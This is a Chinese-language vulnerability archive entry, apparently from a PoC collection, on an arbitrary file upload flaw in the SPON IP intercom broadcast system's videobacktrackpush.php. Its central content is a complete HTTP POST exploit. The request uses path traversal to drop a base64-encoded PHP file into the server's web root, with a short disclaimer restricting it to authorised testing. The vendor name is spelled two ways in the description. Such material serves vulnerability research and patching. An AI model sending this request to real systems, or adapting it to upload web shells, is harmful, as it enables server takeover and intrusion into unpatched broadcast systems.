---
title: 世邦通信SPON-IP网络对讲广播系统videobacktrackpush.php函数任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 世邦通信SPON-IP网络对讲广播系统
published: '2025-03-29'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9021.html
biupoc_url: https://poc.biu.life/ti/E62b1QnoeS2hjZwSU87rTPmKVvCvCclS6LFaWzzXoqJsfRgiljBn_2FzMmJ7Me10cDE3B8fLPk9z8H5WCWldQFpdTR7wEOAoMJntwSjX7q4vMMi4ej9wOvNxXcztNA3eQpF6iJdhbDAX51ujdlfdSSLRIWWdBPG9Cw4
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3933093.html
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://www.ddpoc.com/DVB-2024-6199.html
- https://cn-sec.com/archives/4136751.html
- https://github.com/bmth666/bmth_notes/blob/main/AI%E5%8D%8A%E8%87%AA%E5%8A%A8%E5%8C%96%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E6%9F%90IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9F%EF%BC%88%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91%EF%BC%89.md
---

# 世邦通信SPON-IP网络对讲广播系统videobacktrackpush.php函数任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E62b1QnoeS2hjZwSU87rTPmKVvCvCclS6LFaWzzXoqJsfRgiljBn_2FzMmJ7Me10cDE3B8fLPk9z8H5WCWldQFpdTR7wEOAoMJntwSjX7q4vMMi4ej9wOvNxXcztNA3eQpF6iJdhbDAX51ujdlfdSSLRIWWdBPG9Cw4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：世邦通信SPON-IP网络对讲广播系统
- **收录日期**：2025-03-29
- **PoC 状态**：Public

## 描述

盛邦通信的SPON IP对讲广播系统采用先进的IPAudio技术，通过局域网和广域网以数据包的形式传输音频信号。该系统实现了全数字化的传输。盛邦通信的SPONIP对讲广播系统存在一个漏洞，允许任意文件上传。攻击者可以利用这个漏洞上传任意文件，并获取服务器权限。

## PoC

```http
POST /php/videobacktrackpush.php HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 187
Content-Type: application/x-www-form-urlencoded
User-Agent: Opera/8.54.(X11; Linux i686; fur-IT) Presto/2.9.160 Version/12.00

jsondata[caller]=1&jsondata[callee]=../../../../../../ICPAS/Wnmp/WWW&jsondata[videoname]=IEh1al.php&jsondata[videocontent]=PD9waHAgZWNobyBtZDUoMTAwODY2Nik7dW5saW5rKF9fRklMRV9fKTs/Pg%3d%3d
```

独立文件：[`pocs/2025/2025_世邦通信spon-ip网络对讲广播系统videobacktrackpush-php函数任意文件上传漏洞.http`](../../pocs/2025/2025_世邦通信spon-ip网络对讲广播系统videobacktrackpush-php函数任意文件上传漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9021.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3933093.html
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://www.ddpoc.com/DVB-2024-6199.html
- https://cn-sec.com/archives/4136751.html
- https://github.com/bmth666/bmth_notes/blob/main/AI%E5%8D%8A%E8%87%AA%E5%8A%A8%E5%8C%96%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1-%E6%9F%90IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9F%EF%BC%88%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91%EF%BC%89.md
